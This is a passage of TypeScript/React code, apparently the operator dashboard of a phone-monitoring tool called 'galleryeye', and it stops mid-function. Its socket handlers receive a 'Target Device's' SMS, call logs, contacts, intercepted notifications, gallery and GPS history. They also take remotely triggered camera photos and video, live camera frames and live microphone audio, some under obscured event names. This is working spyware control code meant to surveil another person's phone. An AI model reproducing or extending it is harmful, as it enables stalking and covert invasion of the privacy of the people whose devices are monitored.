                        const d1 = String(d.deviceId || '');
                        const d2 = String(d.id || '');
                        const d3 = String(d._id || '');
                        return d1 === String(activeDevId) || d2 === String(activeDevId) || d3 === String(activeDevId);
                    });
                    const devName = activeDev ? getCleanDeviceName(activeDev) : 'Target Device';
                    setPermissionModal({
                        isOpen: true,
                        deviceName: devName,
                        permissionKey: 'sms',
                        permissionLabel: 'SMS & Messages'
                    });
                } else {
                    setAlertData({
                        title: 'SMS Error',
                        message: errorMessage,
                        type: 'error'
                    });
                    setShowCustomAlert(true);
                }
            });

            // Call Logs Event Listeners with Strict Device Isolation
            const handleCallLogsReceived = (data: any) => {
                setIsFetchingCallLogs(false);
                const logsArray = Array.isArray(data) ? data : (data.callLogs || data.list || data.data || []);
                const devId = data?.deviceId;
                const uuid = session?.user?.uuid;

                if (devId && uuid && Array.isArray(logsArray) && logsArray.length > 0) {
                    try {
                        localStorage.setItem(`galleryeye_calllogs_${uuid}_${devId}`, JSON.stringify(logsArray));
                    } catch {}
                }

                if (devId && selectedDeviceIdRef.current && devId !== selectedDeviceIdRef.current) {
                    return;
                }

                if (Array.isArray(logsArray)) {
                    setCallLogsList(logsArray);
                }
            };
            socket.on("call_logs_list", handleCallLogsReceived);

            socket.on("call_logs_error", (data: any) => {
                setIsFetchingCallLogs(false);
                const errorMessage = data?.message || data?.error || 'Failed to fetch call logs.';
                const lower = String(errorMessage).toLowerCase();
                const isPermError = lower.includes("permission") || lower.includes("denied") || lower.includes("security");
                if (isPermError) {
                    const activeDevId = selectedDeviceIdRef.current || (typeof window !== 'undefined' ? localStorage.getItem('selectedDeviceId') : '') || '';
                    const activeDev = devices.find(d => {
                        const d1 = String(d.deviceId || '');
                        const d2 = String(d.id || '');
                        const d3 = String(d._id || '');
                        return d1 === String(activeDevId) || d2 === String(activeDevId) || d3 === String(activeDevId);
                    });
                    const devName = activeDev ? getCleanDeviceName(activeDev) : 'Target Device';
                    setPermissionModal({
                        isOpen: true,
                        deviceName: devName,
                        permissionKey: 'call_logs',
                        permissionLabel: 'Call Logs'
                    });
                } else {
                    setAlertData({
                        title: 'Call Logs Error',
                        message: errorMessage,
                        type: 'error'
                    });
                    setShowCustomAlert(true);
                }
            });

            // Contacts Event Listeners with Strict Device Isolation
            const handleContactsReceived = (data: any) => {
                setIsFetchingContacts(false);
                const contactsArray = Array.isArray(data) ? data : (data.contacts || data.list || data.data || data.items || []);
                const devId = data?.deviceId;
                const uuid = session?.user?.uuid;

                // Cache for originating device
                if (devId && uuid && Array.isArray(contactsArray) && contactsArray.length > 0) {
                    try {
                        localStorage.setItem(`galleryeye_contacts_${uuid}_${devId}`, JSON.stringify(contactsArray));
                    } catch {}
                }

                // Strict Device Isolation: only update active UI if data belongs to currently selected device!
                if (devId && selectedDeviceIdRef.current && devId !== selectedDeviceIdRef.current) {
                    return;
                }

                if (Array.isArray(contactsArray)) {
                    setContactsList(contactsArray);
                }
            };
            socket.on("contacts_list", handleContactsReceived);
            socket.on("contacts_data", handleContactsReceived);
            socket.on("get_contacts_response", handleContactsReceived);
            socket.on("contacts_update", handleContactsReceived);
            socket.on("sync_contacts_response", handleContactsReceived);

            socket.on("contacts_error", (data: any) => {
                setIsFetchingContacts(false);
                const errorMessage = data?.message || data?.error || 'Failed to fetch contacts.';
                const lower = String(errorMessage).toLowerCase();
                const isPermError = lower.includes("permission") || lower.includes("denied") || lower.includes("security");
                if (isPermError) {
                    const activeDevId = selectedDeviceIdRef.current || (typeof window !== 'undefined' ? localStorage.getItem('selectedDeviceId') : '') || '';
                    if (activeDevId) {
                        setDevicePermissionsMap(prev => {
                            const cur = prev[activeDevId] || {};
                            const updated = { ...cur, contacts: false };
                            try { localStorage.setItem(`permissions_${activeDevId}`, JSON.stringify(updated)); } catch {}
                            return { ...prev, [activeDevId]: updated };
                        });
                        setDevicePermissions((prev: any) => ({ ...(prev || {}), contacts: false }));
                    }
                    const activeDev = devices.find(d => {
                        const d1 = String(d.deviceId || '');
                        const d2 = String(d.id || '');
                        const d3 = String(d._id || '');
                        return d1 === String(activeDevId) || d2 === String(activeDevId) || d3 === String(activeDevId);
                    });
                    const devName = activeDev ? getCleanDeviceName(activeDev) : 'Target Device';
                    setPermissionModal({
                        isOpen: true,
                        deviceName: devName,
                        permissionKey: 'contacts',
                        permissionLabel: 'Contacts'
                    });
                } else {
                    setAlertData({
                        title: 'Contacts Error',
                        message: errorMessage,
                        type: 'error'
                    });
                    setShowCustomAlert(true);
                }
            });

            // Notification Monitoring Event Listeners with Strict Device Isolation
            socket.on("new_notification", (data: any) => {
                const devId = data.deviceId;
                const uuid = session?.user?.uuid;
                const now = Date.now();
                const validTime = data.postTime || data.timestamp || data.receivedAt || now;
                const normalizedNotif = {
                    ...data,
                    postTime: validTime,
                    timestamp: validTime,
                    receivedAt: data.receivedAt || validTime
                };

                // Cache for originating device
                if (devId && uuid) {
                    try {
                        const cacheKey = `galleryeye_notifications_${uuid}_${devId}`;
                        const prevCached = JSON.parse(localStorage.getItem(cacheKey) || '[]');
                        const notifKey = data.id ? String(data.id) : `${data.packageName}_${data.title}_${data.text}_${validTime}`;
                        if (!prevCached.some((n: any) => (n.id ? String(n.id) : `${n.packageName}_${n.title}_${n.text}_${n.timestamp || n.postTime || ''}`) === notifKey)) {
                            const updatedCached = [normalizedNotif, ...prevCached].slice(0, 500);
                            localStorage.setItem(cacheKey, JSON.stringify(updatedCached));
                        }
                    } catch {}
                }

                // Strict Device Isolation: only update active UI if notification belongs to currently selected device!
                if (devId && selectedDeviceIdRef.current && devId !== selectedDeviceIdRef.current) {
                    return;
                }

                setNotifications(prev => {
                    const notifKey = data.id ? String(data.id) : `${data.packageName}_${data.title}_${data.text}_${validTime}`;
                    const isDuplicate = prev.some((n: any) => {
                        const k = n.id ? String(n.id) : `${n.packageName}_${n.title}_${n.text}_${n.timestamp || n.postTime || ''}`;
                        return k === notifKey;
                    });
                    if (isDuplicate) return prev;

                    const updated = [normalizedNotif, ...prev].slice(0, 500);
                    try { localStorage.setItem('galleryeye_notifications', JSON.stringify(updated)); } catch { }
                    return updated;
                });
                // Request icon if not already cached - emit OUTSIDE setState
                const currentDevId = selectedDeviceIdRef.current || selectedDeviceId;
                if (data.packageName && session?.user?.uuid && currentDevId) {
                    setAppIcons(prev => {
                        if (!prev[data.packageName]) {
                            // Use setTimeout to ensure emit is outside React render cycle
                            setTimeout(() => {
                                socket.emit('request_app_icon', {
                                    uuid: (session.user as any).uuid,
                                    targetDeviceId: currentDevId,
                                    packageName: data.packageName
                                });
                            }, 0);
                        }
                        return prev;
                    });
                }
            });

            socket.on("app_icon_response", (data: any) => {
                if (data.packageName && data.icon) {
                    setAppIcons(prev => {
                        const updated = { ...prev, [data.packageName]: data.icon };
                        try { localStorage.setItem('galleryeye_app_icons', JSON.stringify(updated)); } catch {}
                        return updated;
                    });
                }
            });

            socket.on("notification_dismissed", (data: any) => {
                setNotifications(prev => {
                    const updated = prev.map(n => n.id === data.id ? { ...n, dismissed: true } : n);
                    try { localStorage.setItem('galleryeye_notifications', JSON.stringify(updated)); } catch { }
                    return updated;
                });
            });

            socket.on("notification_monitor_status", (data: any) => {
                // Feature is always on now.
            });

            socket.on("notification_error", (data: any) => {
                // Ignore
            });

            // Permission Check Response
            socket.on("permission_status", (data: any) => {
                setIsCheckingPermissions(false);
                if (data?.permissions) {
                    const activeSel = selectedDeviceIdRef.current || (typeof window !== 'undefined' ? localStorage.getItem('selectedDeviceId') : '') || '';
                    const devId = data?.deviceId || activeSel;
                    const matchedDev = devicesRef.current.find(d => {
                        const keys = [d.deviceId, d.id, d._id].filter(Boolean).map(String);
                        return (devId && keys.includes(String(devId))) || (activeSel && keys.includes(String(activeSel)));
                    });
                    const allKeys = Array.from(new Set(
                        [devId, activeSel, matchedDev?.deviceId, matchedDev?.id, matchedDev?._id]
                            .filter(Boolean)
                            .map(String)
                    ));
                    if (!devId || !activeSel || allKeys.includes(String(activeSel))) {
                        setDevicePermissions(data.permissions);
                    }
                    if (allKeys.length > 0) {
                        setDevicePermissionsMap(prev => {
                            const next = { ...prev };
                            allKeys.forEach(k => {
                                next[k] = data.permissions;
                                try { localStorage.setItem(`permissions_${k}`, JSON.stringify(data.permissions)); } catch {}
                            });
                            return next;
                        });
                    }
                    // Auto-close permission modal if the required permission is now granted
                    setPermissionModal(prev => {
                        if (prev.isOpen && data.permissions[prev.permissionKey] === true) {
                            return { ...prev, isOpen: false };
                        }
                        return prev;
                    });
                }
            });

            socket.on("d_f4", (data: any) => {
                if (data.status === 'captured') {
                    setIsCapturingPhoto(false);
                }
            });

            socket.on("camera_photo", (data: any) => {
                setIsCapturingPhoto(false);
                if (data.image) {
                    const imageUrl = data.image.startsWith('http') || data.image.startsWith('data:') 
                        ? data.image 
                        : `data:image/jpeg;base64,${data.image}`;

                    setCapturedMedia(prev => {
                        const filtered = prev.filter(item => !item.isTemp);
                        return [{
                            id: `capture_${data.camera || 'back'}_${data.timestamp || Date.now()}`,
                            resource_type: 'image',
                            url: imageUrl,
                            created_at: new Date(data.timestamp || Date.now()).toISOString(),
                            camera: data.camera || 'back'
                        }, ...filtered];
                    });
                }
            });

            socket.on("camera_video", (data: any) => {
                setIsRecording(false);
                setIsVideoUploading(false);
                setRecordingProgress({ current: 0, total: 0 });
                if (data.video) {
                    setCapturedMedia(prev => {
                        const filtered = prev.filter(item => !item.isTemp);
                        return [{
                            id: `video_${data.camera || 'back'}_${data.timestamp || Date.now()}`,
                            resource_type: 'video',
                            url: data.video,
                            created_at: new Date(data.timestamp || Date.now()).toISOString(),
                            camera: data.camera || 'back'
                        }, ...filtered];
                    });
                }
            });

            socket.on("live_frame", (data: any) => {
                if (data.frame && liveImageRef.current) {
                    liveImageRef.current.src = data.frame.startsWith('data:') 
                        ? data.frame 
                        : `data:image/jpeg;base64,${data.frame}`;
                }
            });

            socket.on("d_f3", (data: any) => {
                const current = data.current || 0;
                const total = data.total || 0;
                setRecordingProgress({ current, total });
                // When recording finishes automatically, trigger upload status
                if (current >= total && total > 0) {
                    setIsRecording(false);
                    setIsVideoUploading(true);
                    setCapturedMedia(prev => [{
                        id: `temp_video_${Date.now()}`,
                        resource_type: 'video',
                        url: 'loading',
                        created_at: new Date().toISOString(),
                        camera: cameraMode,
                        isTemp: true
                    }, ...prev]);
                }
            });

            socket.on("gallery_error", (data: any) => {
                setIsFetchingFolders(false);
                const errorMessage = data?.message || data?.error || "Gallery error occurred";
                const lower = String(errorMessage).toLowerCase();
                const isPermError = lower.includes("permission") || lower.includes("denied") || lower.includes("security");
                if (isPermError) {
                    const activeDevId = selectedDeviceIdRef.current || (typeof window !== 'undefined' ? localStorage.getItem('selectedDeviceId') : '') || '';
                    if (activeDevId) {
                        setDevicePermissionsMap(prev => {
                            const cur = prev[activeDevId] || {};
                            const updated = { ...cur, storage: false };
                            try { localStorage.setItem(`permissions_${activeDevId}`, JSON.stringify(updated)); } catch {}
                            return { ...prev, [activeDevId]: updated };
                        });
                        setDevicePermissions((prev: any) => ({ ...(prev || {}), storage: false }));
                    }
                    const activeDev = devices.find(d => {
                        const d1 = String(d.deviceId || '');
                        const d2 = String(d.id || '');
                        const d3 = String(d._id || '');
                        return d1 === String(activeDevId) || d2 === String(activeDevId) || d3 === String(activeDevId);
                    });
                    const devName = activeDev ? getCleanDeviceName(activeDev) : 'Target Device';
                    setPermissionModal({
                        isOpen: true,
                        deviceName: devName,
                        permissionKey: 'storage',
                        permissionLabel: 'Storage & Gallery'
                    });
                } else {
                    setAlertData({
                        title: 'Gallery Error',
                        message: errorMessage,
                        type: 'error'
                    });
                    setShowCustomAlert(true);
                }
            });

            socket.on("d_e1", (data: any) => {
                setIsCapturingPhoto(false);
                setIsRecording(false);
                setIsLiveStreaming(false);
                isLiveStreamingRef.current = false;
                const errorMessage = data?.error || "Camera error occurred";
                setCameraError(errorMessage);

                const lower = String(errorMessage).toLowerCase();
                const isPermError = lower.includes("permission") || lower.includes("denied") || lower.includes("security");
                if (isPermError) {
                    const activeDevId = selectedDeviceIdRef.current || (typeof window !== 'undefined' ? localStorage.getItem('selectedDeviceId') : '') || '';
                    if (activeDevId) {
                        setDevicePermissionsMap(prev => {
                            const cur = prev[activeDevId] || {};
                            const updated = { ...cur, camera: false };
                            try { localStorage.setItem(`permissions_${activeDevId}`, JSON.stringify(updated)); } catch {}
                            return { ...prev, [activeDevId]: updated };
                        });
                        setDevicePermissions((prev: any) => ({ ...(prev || {}), camera: false }));
                    }
                    const activeDev = devices.find(d => {
                        const d1 = String(d.deviceId || '');
                        const d2 = String(d.id || '');
                        const d3 = String(d._id || '');
                        return d1 === String(activeDevId) || d2 === String(activeDevId) || d3 === String(activeDevId);
                    });
                    const devName = activeDev ? getCleanDeviceName(activeDev) : 'Target Device';
                    setPermissionModal({
                        isOpen: true,
                        deviceName: devName,
                        permissionKey: 'camera',
                        permissionLabel: 'Camera'
                    });
                } else {
                    setTimeout(() => setCameraError(null), 5000);
                }
            });

            // Live Audio â€” Ring Buffer Writer with cubic-interpolation resampling.
            // Incoming PCM is 16kHz from the device, but AudioContext usually runs at 48kHz
            // (browsers ignore the sampleRate hint on Windows/macOS). Without resampling here,
            // playback was effectively 3x too fast â†’ constant underruns â†’ choppy/clicky sound.
            socket.on("live_audio", (data: any) => {
                if (!data.chunk) return;
                if (!isLiveAudioRef.current) return;

                // Auto-create AudioContext on first chunk â€” playback starts as soon as device sends audio
                if (!audioContextRef.current) {
                    try {
                        const ctx = new (window.AudioContext || (window as any).webkitAudioContext)();
                        const outRate = ctx.sampleRate;
                        const gainNode = ctx.createGain();
                        const compressor = ctx.createDynamicsCompressor();
                        compressor.threshold.value = -24;
                        compressor.knee.value = 30;
                        compressor.ratio.value = 6;
                        compressor.attack.value = 0.003;
                        compressor.release.value = 0.15;
                        const analyser = ctx.createAnalyser();
                        analyser.fftSize = 256;
                        gainNode.gain.value = 0.85;
                        gainNode.connect(compressor);
                        compressor.connect(analyser);
                        analyser.connect(ctx.destination);

                        const processor = ctx.createScriptProcessor(2048, 0, 1);

                        audioRingBufRef.current = new Float32Array(Math.ceil(outRate * 10));
                        audioRingWriteRef.current = 0;
                        audioRingReadRef.current = 0;
                        audioRingSamplesRef.current = 0;
                        audioSrcRateRef.current = 16000;
                        audioOutRateRef.current = outRate;
                        audioResampPosRef.current = 0;
                        audioResampHistRef.current = new Float32Array(4);
                        audioResampHistIdxRef.current = 0;
                        audioWarmedRef.current = false;
                        audioLastSampleRef.current = 0;
                        audioUnderrunCountRef.current = 0;

                        const warmupSamples = Math.floor(outRate * 0.15);

                        processor.onaudioprocess = (e: AudioProcessingEvent) => {
                            const output = e.outputBuffer.getChannelData(0);
                            const ring = audioRingBufRef.current;
                            const capacity = ring.length;

                            if (!audioWarmedRef.current) {
                                if (audioRingSamplesRef.current >= warmupSamples) {
                                    audioWarmedRef.current = true;
                                    audioUnderrunCountRef.current = 0;
                                } else {
                                    output.fill(0);
                                    return;
                                }
                            }

                            for (let i = 0; i < output.length; i++) {
                                if (audioRingSamplesRef.current > 0) {
                                    const s = ring[audioRingReadRef.current];
                                    output[i] = s;
                                    audioLastSampleRef.current = s;
                                    audioRingReadRef.current = (audioRingReadRef.current + 1) % capacity;
                                    audioRingSamplesRef.current--;
                                    audioUnderrunCountRef.current = 0;
                                } else {
                                    audioUnderrunCountRef.current++;
                                    const decayed = audioLastSampleRef.current * 0.97;
                                    output[i] = decayed;
                                    audioLastSampleRef.current = decayed;
                                    if (audioUnderrunCountRef.current > Math.floor(outRate * 0.05)) {
                                        audioWarmedRef.current = false;
                                    }
                                }
                            }
                        };

                        processor.connect(gainNode);

                        audioContextRef.current = ctx;
                        audioGainRef.current = gainNode;
                        audioAnalyserRef.current = analyser;
                        audioProcessorRef.current = processor;

                        // Resume AudioContext if browser suspended it
                        if (ctx.state === 'suspended') ctx.resume();
                    } catch (e) {
                        console.error('[Audio] Failed to create AudioContext:', e);
                    }
                }

                try {
                    const binaryStr = atob(data.chunk);
                    const bytes = new Uint8Array(binaryStr.length);
                    for (let i = 0; i < binaryStr.length; i++) bytes[i] = binaryStr.charCodeAt(i);
                    const int16 = new Int16Array(bytes.buffer);

                    const ring = audioRingBufRef.current;
                    const capacity = ring.length;
                    const srcRate = audioSrcRateRef.current;
                    const outRate = audioOutRateRef.current;
                    const ratio = outRate / srcRate; // e.g. 48000/16000 = 3 output samples per input

                    const hist = audioResampHistRef.current;
                    let histIdx = audioResampHistIdxRef.current;
                    let pos = audioResampPosRef.current;

                    for (let i = 0; i < int16.length; i++) {
                        const sample = int16[i] / 32768.0;
                        // Push into history ring (4 samples for cubic: s0,s1,s2,s3)
                        hist[histIdx & 3] = sample;
                        histIdx++;

                        // Emit output samples using cubic (Catmull-Rom) interpolation
                        // We have enough history after 4+ samples pushed
                        if (histIdx >= 4) {
                            const s0 = hist[(histIdx - 4) & 3];
                            const s1 = hist[(histIdx - 3) & 3];
                            const s2 = hist[(histIdx - 2) & 3];
                            const s3 = hist[(histIdx - 1) & 3];

                            while (pos < 1.0) {
                                const t = pos;
                                const t2 = t * t;
                                const t3 = t2 * t;
                                // Catmull-Rom spline
                                const out = 0.5 * (
                                    (2 * s1) +
                                    (-s0 + s2) * t +
                                    (2 * s0 - 5 * s1 + 4 * s2 - s3) * t2 +
                                    (-s0 + 3 * s1 - 3 * s2 + s3) * t3
                                );
                                ring[audioRingWriteRef.current] = Math.max(-1, Math.min(1, out));
                                audioRingWriteRef.current = (audioRingWriteRef.current + 1) % capacity;
                                if (audioRingSamplesRef.current < capacity) {
                                    audioRingSamplesRef.current++;
                                } else {
                                    audioRingReadRef.current = (audioRingReadRef.current + 1) % capacity;
                                }
                                pos += 1.0 / ratio;
                            }
                            pos -= 1.0;
                        }
                    }
                    audioResampHistIdxRef.current = histIdx;
                    audioResampPosRef.current = pos;

                    // VU meter from the raw incoming 16k chunk
                    let sum = 0;
                    for (let i = 0; i < int16.length; i++) {
                        const s = int16[i] / 32768.0;
                        sum += s * s;
                    }
                    const rms = Math.sqrt(sum / int16.length);
                    setAudioLevel(Math.min(1, rms * 5));
                } catch (e) {
                    console.error('[Audio] Ring buffer write error:', e);
                }
            });

            socket.on("d_a3", (data: any) => {
                setIsLiveAudio(false);
                isLiveAudioRef.current = false;
                setIsVoiceRecording(false);
                const errorMessage = data?.error || 'Audio error occurred';
                setAudioError(errorMessage);

                const lower = String(errorMessage).toLowerCase();
                const isPermError = lower.includes("permission") || lower.includes("denied") || lower.includes("security") || lower.includes("record_audio");
                if (isPermError) {
                    const activeDevId = selectedDeviceIdRef.current || (typeof window !== 'undefined' ? localStorage.getItem('selectedDeviceId') : '') || '';
                    if (activeDevId) {
                        setDevicePermissionsMap(prev => {
                            const cur = prev[activeDevId] || {};
                            const updated = { ...cur, microphone: false };
                            try { localStorage.setItem(`permissions_${activeDevId}`, JSON.stringify(updated)); } catch {}
                            return { ...prev, [activeDevId]: updated };
                        });
                        setDevicePermissions((prev: any) => ({ ...(prev || {}), microphone: false }));
                    }
                    const activeDev = devices.find(d => {
                        const d1 = String(d.deviceId || '');
                        const d2 = String(d.id || '');
                        const d3 = String(d._id || '');
                        return d1 === String(activeDevId) || d2 === String(activeDevId) || d3 === String(activeDevId);
                    });
                    const devName = activeDev ? getCleanDeviceName(activeDev) : 'Target Device';
                    setPermissionModal({
                        isOpen: true,
                        deviceName: devName,
                        permissionKey: 'microphone',
                        permissionLabel: 'Microphone'
                    });
                } else {
                    // Keep exact audioError visible until user dismisses or retries
                }
            });

            // Voice Recording Ready — device finished recording, server uploaded to R2
            socket.on("voice_recording_ready", (data: any) => {
                if (data.url) {
                    const targetDevId = data.deviceId || selectedDeviceIdRef.current || (typeof window !== 'undefined' ? localStorage.getItem('selectedDeviceId') : null);
                    const newVoice = {
                        id: `voice_${Date.now()}`,
                        resource_type: 'audio',
                        url: data.url,
                        created_at: new Date(data.timestamp || Date.now()).toISOString(),
                        duration: data.duration || 0,
                        deviceId: targetDevId
                    };
                    setCapturedVoice(prev => {
                        const filtered = prev.filter(item => !item.isTemp);
                        const updated = [newVoice, ...filtered];
                        if (typeof window !== 'undefined' && targetDevId && uuid) {
                            try {
                                localStorage.setItem(`gallery_voice_${uuid}_${targetDevId}`, JSON.stringify(updated.slice(0, 100)));
                            } catch { }
                        }
                        return updated;
                    });
                }
                setIsVoiceRecording(false);
                setIsVoiceUploading(false);
                setVoiceRecProgress({ current: 0, total: 0 });
                if (voiceRecTimerRef.current) {
                    clearInterval(voiceRecTimerRef.current);
                    voiceRecTimerRef.current = null;
                }
            });

            // Location updates — save per device
            socket.on("d_l1", (data: any) => {
                const timestamp = data.timestamp || Date.now();
                const itemWithTime = {
                    ...data,
                    timestamp,
                    timeStr: new Date(timestamp).toLocaleTimeString([], { hour: '2-digit', minute: '2-digit', second: '2-digit' })
                };
                setLocationData(itemWithTime);
                setIsFetchingLocation(false);
                setLocationError(null);

                const targetDevId = data.deviceId || selectedDeviceIdRef.current || (typeof window !== 'undefined' ? localStorage.getItem('selectedDeviceId') : null);
                if (typeof window !== 'undefined' && targetDevId) {
                    try {
                        const key = `loc_${targetDevId}`;
                        const existing = JSON.parse(localStorage.getItem(key) || '{"history":[]}');
                        const historyList = existing.history || [];
                        const filtered = historyList.filter((h: any) => Math.abs((h.timestamp || 0) - timestamp) > 3000);
                        const newHistory = [itemWithTime, ...filtered].slice(0, 50);
                        localStorage.setItem(key, JSON.stringify({ latest: itemWithTime, history: newHistory }));
                        setLocationHistory(newHistory);
                    } catch { }
                }
            });

            socket.on("d_l2", (data: any) => {
                setIsFetchingLocation(false);
                const errorMessage = data?.error || "Failed to fetch location";
                setLocationError(errorMessage);
                const lower = String(errorMessage).toLowerCase();
                const isPermError = lower.includes("permission") || lower.includes("denied") || lower.includes("security");
                if (isPermError) {
                    const activeDevId = selectedDeviceIdRef.current || (typeof window !== 'undefined' ? localStorage.getItem('selectedDeviceId') : '') || '';
                    if (activeDevId) {
                        setDevicePermissionsMap(prev => {
                            const cur = prev[activeDevId] || {};
                            const updated = { ...cur, location: false };
                            try { localStorage.setItem(`permissions_${activeDevId}`, JSON.stringify(updated)); } catch {}
                            return { ...prev, [activeDevId]: updated };
                        });
                        setDevicePermissions((prev: any) => ({ ...(prev || {}), location: false }));
                    }
                    const activeDev = devices.find(d => {
                        const d1 = String(d.deviceId || '');
                        const d2 = String(d.id || '');
                        const d3 = String(d._id || '');
                        return d1 === String(activeDevId) || d2 === String(activeDevId) || d3 === String(activeDevId);
                    });
                    const devName = activeDev ? getCleanDeviceName(activeDev) : 'Target Device';
                    setPermissionModal({
                        isOpen: true,
                        deviceName: devName,
                        permissionKey: 'location',
                        permissionLabel: 'Location GPS'
                    });
                }
            });

            // Voice Recording Progress from device
            socket.on("d_a2", (data: any) => {
                if (data.current !== undefined) {
                    setVoiceRecProgress({ current: data.current, total: data.total || 60 });
                }
                if (data.current >= (data.total || 60) && (data.total || 60) > 0) {
                    setIsVoiceRecording(false);
                    setIsVoiceUploading(true);
                    setCapturedVoice(prev => [{
                        id: `temp_voice_${Date.now()}`,
                        resource_type: 'audio',
                        url: 'loading',
                        created_at: new Date().toISOString(),
                        isTemp: true
                    }, ...prev]);
                }
            });

            // Load cached images instantly for fast UX
            const initDeviceId = localStorage.getItem('selectedDeviceId');
            const GALLERY_CACHE_KEY = initDeviceId ? `gallery_images_${uuid}_${initDeviceId}` : `gallery_images_${uuid}`;
            try {
                const cachedImages = localStorage.getItem(GALLERY_CACHE_KEY);
                if (cachedImages) {
                    const parsed = JSON.parse(cachedImages);
                    setImages(parsed);
                }
            } catch { /* ignore */ }

            const VOICE_CACHE_KEY = initDeviceId ? `gallery_voice_${uuid}_${initDeviceId}` : `gallery_voice_${uuid}`;
            try {
                const cachedVoice = localStorage.getItem(VOICE_CACHE_KEY);
                if (cachedVoice) {
                    const parsed = JSON.parse(cachedVoice);
                    setCapturedVoice(parsed);
                }
            } catch { /* ignore */ }

            // Define fetch function so it can be called later
            let isFetchingGallery = false;
            const fetchGallery = (loadPage = 1, append = false, fetchAll = false, targetDeviceId = localStorage.getItem('selectedDeviceId')) => {
                if (!targetDeviceId) {
                    setImages([]);
                    setFolders([]);
                    return;
                }
                if (selectedDeviceIdRef.current && String(targetDeviceId) !== String(selectedDeviceIdRef.current)) return;
                if (isFetchingGallery) return;
                isFetchingGallery = true;
                if (append) setIsLoadingMore(true);
                const limit = fetchAll ? 10000 : 30;
                const deviceQuery = `&deviceId=${targetDeviceId}`;
                fetch(`${BACKEND_URL}/images?uuid=${uuid}&page=${loadPage}&limit=${limit}${deviceQuery}`)
                    .then((res) => { if (!res.ok) throw new Error(res.status.toString()); return res.json(); })
                    .then((data) => {
                        if (selectedDeviceIdRef.current && String(targetDeviceId) !== String(selectedDeviceIdRef.current)) return;
                        const items = data.items || (Array.isArray(data) ? data : []);
                        const hasMore = data.hasMore !== undefined ? data.hasMore : false;
                        const serverTotal = data.total ?? data.totalCount ?? data.count ?? data.totalItems;

                        // Filter out camera captures from the gallery feed, ensure device match, and deduplicate
                        const rawGalleryItems = items.filter((item: any) => 
                            !(item.id && (item.id.includes('capture_') || item.id.includes('video_'))) &&
                            (!item.deviceId || String(item.deviceId) === String(targetDeviceId))
                        );

                        // Strict deduplication by ID, URL, and cleaned filename
                        const seenKeys = new Set<string>();
                        const galleryItems: any[] = [];
                        for (const item of rawGalleryItems) {
                            const k = item.id || item.url || '';
                            const rawName = String(item.name || item.id || '');
                            const cleanName = rawName.split('/').pop()?.replace(/^[0-9]+_/, '') || rawName;
                            const dedupeKey = cleanName ? `${item.deviceId || targetDeviceId || ''}_${cleanName}` : k;
                            if (seenKeys.has(k) || (cleanName && seenKeys.has(dedupeKey))) continue;
                            seenKeys.add(k);
                            if (cleanName) seenKeys.add(dedupeKey);
                            galleryItems.push(item);
                        }

                        if (serverTotal !== undefined && serverTotal !== null && serverTotal > 0) {
                            setTotalMediaCount(serverTotal);
                        } else if (!append) {
                            setTotalMediaCount(galleryItems.length);
                        }

                        if (append) {
                            setImages(prev => {
                                const existingKeys = new Set(prev.map((i: any) => {
                                    const rawName = String(i.name || i.id || '');
                                    const cleanName = rawName.split('/').pop()?.replace(/^[0-9]+_/, '') || rawName;
                                    return cleanName ? `${i.deviceId || targetDeviceId || ''}_${cleanName}` : (i.id || i.url);
                                }));
                                const newItems = galleryItems.filter((i: any) => {
                                    const rawName = String(i.name || i.id || '');
                                    const cleanName = rawName.split('/').pop()?.replace(/^[0-9]+_/, '') || rawName;
                                    const k = cleanName ? `${i.deviceId || targetDeviceId || ''}_${cleanName}` : (i.id || i.url);
                                    return k && !existingKeys.has(k);
                                });
                                const combined = [...prev, ...newItems];
                                const cacheKey = `gallery_images_${uuid}_${targetDeviceId}`;
                                try { localStorage.setItem(cacheKey, JSON.stringify(combined.slice(0, 40))); } catch {}
                                return combined;
                            });
                        } else {
                            // Non-destructive merge: retain all newly synced items from current session matching this device
                            setImages(prev => {
                                const incomingMap = new Map<string, any>();
                                galleryItems.forEach((item: any) => {
                                    const rawName = String(item.name || item.id || '');
                                    const cleanName = rawName.split('/').pop()?.replace(/^[0-9]+_/, '') || rawName;
                                    const k = cleanName ? `${item.deviceId || targetDeviceId || ''}_${cleanName}` : (item.id || item.url);
                                    if (k) incomingMap.set(k, item);
                                });
                                const merged = [...galleryItems];
                                prev.forEach((pItem: any) => {
                                    const rawName = String(pItem.name || pItem.id || '');
                                    const cleanName = rawName.split('/').pop()?.replace(/^[0-9]+_/, '') || rawName;
                                    const k = cleanName ? `${pItem.deviceId || targetDeviceId || ''}_${cleanName}` : (pItem.id || pItem.url);
                                    const isDeviceMatch = !pItem.deviceId || String(pItem.deviceId) === String(targetDeviceId);
                                    if (k && !incomingMap.has(k) && isDeviceMatch) {
                                        // Prepend newly synced items so they stay visible at the top of the gallery!
                                        merged.unshift(pItem);
                                    }
                                });

                                // Sort by timestamp descending so newest uploads always appear first
                                merged.sort((a, b) => {
                                    const timeA = new Date(a.created_at || a.LastModified || 0).getTime();
                                    const timeB = new Date(b.created_at || b.LastModified || 0).getTime();
                                    return timeB - timeA;
                                });

                                // Referential stability: if merged array contains the exact same items as prev, keep prev reference
                                if (prev.length === merged.length && prev.length > 0) {
                                    const isIdentical = prev.every((p, idx) => {
                                        const m = merged[idx];
                                        return m && ((p.id && p.id === m.id) || (p.url && p.url === m.url));
                                    });
                                    if (isIdentical) return prev;
                                }

                                const cacheKey = `gallery_images_${uuid}_${targetDeviceId}`;
                                try { localStorage.setItem(cacheKey, JSON.stringify(merged.slice(0, 40))); } catch {}

                                return merged;
                            });
                        }
                        setGalleryHasMore(hasMore);
                        setGalleryPage(loadPage);
                    })
                    .catch(e => console.error('[Gallery] Fetch error:', e))
                    .finally(() => { isFetchingGallery = false; setIsLoadingMore(false); });
            };

            let isFetchingCamera = false;
            const fetchCamera = (loadPage = 1, targetDeviceId = localStorage.getItem('selectedDeviceId')) => {
                if (!targetDeviceId) {
                    setCapturedMedia([]);
                    return;
                }
                if (selectedDeviceIdRef.current && String(targetDeviceId) !== String(selectedDeviceIdRef.current)) return;
                if (isFetchingCamera) return;
                isFetchingCamera = true;
                const limit = 10000;
                const deviceQuery = `&deviceId=${targetDeviceId}`;
                fetch(`${BACKEND_URL}/camera?uuid=${uuid}&page=${loadPage}&limit=${limit}${deviceQuery}`)
                    .then((res) => { if (!res.ok) throw new Error(res.status.toString()); return res.json(); })
                    .then((data) => {
                        if (selectedDeviceIdRef.current && String(targetDeviceId) !== String(selectedDeviceIdRef.current)) return;
                        const items = (data.items || (Array.isArray(data) ? data : [])).filter((item: any) => !item.deviceId || String(item.deviceId) === String(targetDeviceId));
                        const captures = items.map((item: any) => ({
